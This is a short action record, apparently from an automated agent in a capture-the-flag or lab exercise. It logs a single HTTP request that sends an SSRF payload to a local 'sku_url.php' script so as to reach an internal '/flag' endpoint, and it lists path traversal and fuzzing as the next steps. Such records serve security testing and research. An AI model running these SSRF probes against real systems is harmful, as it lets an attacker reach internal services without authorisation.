# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 探测内部API特殊端点(/flag,/admin,/debug)及/sku_process参数

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含flag或异常信息泄露","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://127.0.0.1:4455/flag","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"探测内部API特殊端点(/flag,/admin,/debug)及/sku_process参数","identifier":"ssrf_internal_api_special_endpoints","next_movements":[{"id":"internal_api_path_traversal","op":"done"},{"id":"internal_api_json_array_fuzz","op":"doing"}]}
```

